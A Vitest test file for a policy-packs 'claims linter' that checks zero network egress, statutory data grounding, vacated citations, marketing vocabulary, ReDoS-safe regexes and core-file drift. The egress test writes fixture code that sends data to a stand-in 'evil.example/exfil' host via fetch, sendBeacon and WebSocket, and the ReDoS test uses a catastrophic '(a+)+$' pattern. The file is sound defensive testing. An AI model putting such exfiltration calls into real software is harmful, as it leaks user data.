import { describe, it, expect } from 'vitest';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  auditZeroEgress,
  auditStatutoryGrounding,
  auditNoVacatedCitations,
  auditVocabulary,
  auditReDoSSafety,
  auditCoreIntegrity,
  runAllAudits,
  testNetworkPrimitive,
  scanSourceForNetworkPrimitives,
  scanDocumentationForVocabulary,
} from '../scripts/audit-claims.mjs';

function withTempWorkspace(fn: (root: string) => void): void {
  const root = mkdtempSync(join(tmpdir(), 'policy-packs-audit-'));
  try {
    fn(root);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
}

describe('Claims, Invariants and Zero-Egress Linter (claims-linter.test.ts)', () => {
  it('runs all automated claims, grounding, vocabulary, and ReDoS audits with zero errors', () => {
    const errors = runAllAudits();
    expect(errors).toEqual([]);
  });

  it('Audit 1 (auditZeroEgress): rejects forbidden network primitives in src/ and dist/ while ignoring comments', () => {
    withTempWorkspace((root) => {
      mkdirSync(join(root, 'src', 'bad'), { recursive: true });
      mkdirSync(join(root, 'dist'), { recursive: true });

      writeFileSync(
        join(root, 'src', 'bad', 'egress.ts'),
        [
          '// fetch("https://comment-only.example")',
          '/* new WebSocket("wss://block-comment.example") */',
          'export const leak = () => fetch("https://evil.example/exfil");',
          'export const beacon = () => navigator.sendBeacon("/collect");',
        ].join('\n'),
      );
      writeFileSync(
        join(root, 'dist', 'bundle.js'),
        'const ws = new WebSocket("wss://evil.example");\n',
      );

      const errors: string[] = [];
      auditZeroEgress(errors, root);
      expect(errors.length).toBe(3);
      expect(errors.some((e) => e.includes('src/bad/egress.ts:3'))).toBe(true);
      expect(errors.some((e) => e.includes('src/bad/egress.ts:4'))).toBe(true);
      expect(errors.some((e) => e.includes('dist/bundle.js:1'))).toBe(true);
    });

    // Direct primitive checks
    expect(testNetworkPrimitive('const r = await fetch("/api");')).toBe(true);
    expect(testNetworkPrimitive('const x = new XMLHttpRequest();')).toBe(true);
    expect(testNetworkPrimitive('window["fetch"]("https://x.test");')).toBe(true);
    expect(testNetworkPrimitive('import("https://cdn.example/mod.js");')).toBe(true);
    expect(testNetworkPrimitive('document.createElement("script");')).toBe(true);
    expect(testNetworkPrimitive('// fetch("https://commented.example")')).toBe(false);
    expect(scanSourceForNetworkPrimitives('const url = "https://official.gov";\n', 'src/clean.ts')).toEqual([]);
  });

  it('Audit 2 (auditStatutoryGrounding): rejects missing domain dirs, empty datasets, missing/invalid dates, and <15 packs', () => {
    withTempWorkspace((root) => {
      // Only create 3 domains (leaving healthcare & warranties missing), plus empty array, missing date, bad date
      for (const domain of ['subscriptions', 'tenancy', 'wage']) {
        mkdirSync(join(root, 'src', domain, 'data'), { recursive: true });
      }
      writeFileSync(join(root, 'src', 'subscriptions', 'data', 'empty.json'), '[]');
      writeFileSync(join(root, 'src', 'tenancy', 'data', 'missing-date.json'), JSON.stringify({ rules: [] }));
      writeFileSync(
        join(root, 'src', 'wage', 'data', 'bad-date.json'),
        JSON.stringify({ metadata: { lastAudited: '09/01/2026' } }),
      );

      const errors: string[] = [];
      auditStatutoryGrounding(errors, root);

      expect(errors.some((e) => e.includes('Missing data directory for domain: healthcare'))).toBe(true);
      expect(errors.some((e) => e.includes('Missing data directory for domain: warranties'))).toBe(true);
      expect(errors.some((e) => e.includes('Empty dataset array in subscriptions/data/empty.json'))).toBe(true);
      expect(errors.some((e) => e.includes('Missing lastAudited / lastVerifiedDate in tenancy/data/missing-date.json'))).toBe(true);
      expect(errors.some((e) => e.includes("Invalid lastAudited date format '09/01/2026' in wage/data/bad-date.json"))).toBe(true);
      expect(errors.some((e) => e.includes('Expected at least 15 statutory policy packs'))).toBe(true);
    });
  });

  it('Audit 2b (auditNoVacatedCitations): rejects vacated 16 CFR Part 425 / § 425 citations via override and disk scan', () => {
    const overrideErrors: string[] = [];
    auditNoVacatedCitations(overrideErrors, [
      { label: 'us-federal.json:AR-001:statute.code', value: '15 U.S.C. § 8403 / 16 CFR Part 425' },
      { label: 'ftc.json:FTC-CTC-01:statutoryCitation', value: '16 CFR § 425' },
    ]);
    expect(overrideErrors.length).toBe(2);
    expect(overrideErrors[0]).toContain('16 CFR Part 425');

    withTempWorkspace((root) => {
      mkdirSync(join(root, 'src', 'subscriptions', 'data'), { recursive: true });
      writeFileSync(
        join(root, 'src', 'subscriptions', 'data', 'us-federal.json'),
        JSON.stringify({
          description: 'Clean',
          rules: [{ id: 'AR-999', explanation: 'Enforced under 16 CFR Part 425.' }],
        }),
      );
      const diskErrors: string[] = [];
      auditNoVacatedCitations(diskErrors, null, root);
      expect(diskErrors.length).toBe(1);
      expect(diskErrors[0]).toContain('us-federal.json:AR-999:explanation');
    });
  });

  it('Audit 3 (auditVocabulary): rejects prohibited marketing buzzwords in docs while permitting policy self-references', () => {
    withTempWorkspace((root) => {
      mkdirSync(join(root, 'docs'), { recursive: true });
      writeFileSync(
        join(root, 'README.md'),
        [
          'This linter prohibits unprovable adjectives like bulletproof.',
          'Our parser is bulletproof and rock solid with conclusive results.',
        ].join('\n'),
      );
      writeFileSync(
        join(root, 'docs', 'GUIDE.md'),
        'Infinitely scalable and definitive legal protection.\n',
      );

      const errors: string[] = [];
      auditVocabulary(errors, root);

      // Line 1 of README.md is exempted; line 2 hits 3 words; docs/GUIDE.md hits 2 words
      expect(errors.length).toBe(5);
      expect(errors.some((e) => e.includes('README.md:2'))).toBe(true);
      expect(errors.some((e) => e.includes('docs/GUIDE.md:1'))).toBe(true);
      expect(errors.some((e) => e.includes('README.md:1'))).toBe(false);
    });

    const coreVocabErrors = scanDocumentationForVocabulary('Conclusive proof.\n', 'ARCHITECTURE.md');
    expect(coreVocabErrors.length).toBe(1);
    expect(coreVocabErrors[0]).toContain('conclusive');
  });

  it('Audit 4 (auditReDoSSafety): rejects non-safeRegex patterns, invalid RegExp syntax, and timeout probe violations', () => {
    withTempWorkspace((root) => {
      mkdirSync(join(root, 'src', 'subscriptions', 'data'), { recursive: true });
      mkdirSync(join(root, 'src', 'tenancy', 'data'), { recursive: true });
      mkdirSync(join(root, 'src', 'warranties', 'data'), { recursive: true });

      writeFileSync(
        join(root, 'src', 'subscriptions', 'data', 'us-federal.json'),
        JSON.stringify({
          rules: [
            { id: 'BAD-REDOS', patterns: ['(a+)+$'] },
            { id: 'BAD-SYNTAX', patterns: ['[unclosed'] },
          ],
        }),
      );
      writeFileSync(
        join(root, 'src', 'tenancy', 'data', 'CA.json'),
        JSON.stringify({
          rules: [{ id: 'TEN-BAD', triggerPatterns: ['(invalid'], contraIndicatorPatterns: [] }],
        }),
      );
      writeFileSync(
        join(root, 'src', 'warranties', 'data', 'federal.json'),
        JSON.stringify({
          federalRules: [{ id: 'WAR-BAD', pattern: '*bad-quantifier' }],
        }),
      );

      const errors: string[] = [];
      auditReDoSSafety(errors, root);

      expect(errors.some((e) => e.includes('Strict ReDoS failure in src/subscriptions/data/us-federal.json rule BAD-REDOS'))).toBe(true);
      expect(errors.some((e) => e.includes('Invalid RegExp pattern in src/subscriptions/data/us-federal.json: [unclosed'))).toBe(true);
      expect(errors.some((e) => e.includes('Invalid RegExp pattern in subscriptions/us-federal.json: [unclosed'))).toBe(true);
      expect(errors.some((e) => e.includes('Invalid RegExp pattern in tenancy/CA.json: (invalid'))).toBe(true);
      expect(errors.some((e) => e.includes('Invalid RegExp pattern in warranties/federal.json: *bad-quantifier'))).toBe(true);

      // Deterministic timeout threshold branch check
      const timeoutErrors: string[] = [];
      auditReDoSSafety(timeoutErrors, root, -1);
      expect(timeoutErrors.some((e) => e.includes('ReDoS execution timeout probe exceeded'))).toBe(true);
    });
  });

  it('Audit 5 (auditCoreIntegrity): rejects missing canonical core and drifted sibling core files', () => {
    withTempWorkspace((root) => {
      const repoRoot = join(root, 'policy-packs');
      mkdirSync(join(repoRoot, 'scripts'), { recursive: true });

      // 1. Missing canonical core
      const missingErrors: string[] = [];
      auditCoreIntegrity(missingErrors, repoRoot, root);
      expect(missingErrors).toEqual(['Missing canonical scripts/claims-linter-core.mjs in policy-packs.']);

      // 2. Drifted sibling core
      writeFileSync(join(repoRoot, 'scripts', 'claims-linter-core.mjs'), '// canonical\n');
      mkdirSync(join(root, 'lease-audit', 'scripts'), { recursive: true });
      writeFileSync(join(root, 'lease-audit', 'scripts', 'claims-linter-core.mjs'), '// drifted!\n');

      const driftErrors: string[] = [];
      auditCoreIntegrity(driftErrors, repoRoot, root);
      expect(driftErrors.length).toBe(1);
      expect(driftErrors[0]).toContain('Claims linter core drift detected in lease-audit');
    });
  });
});
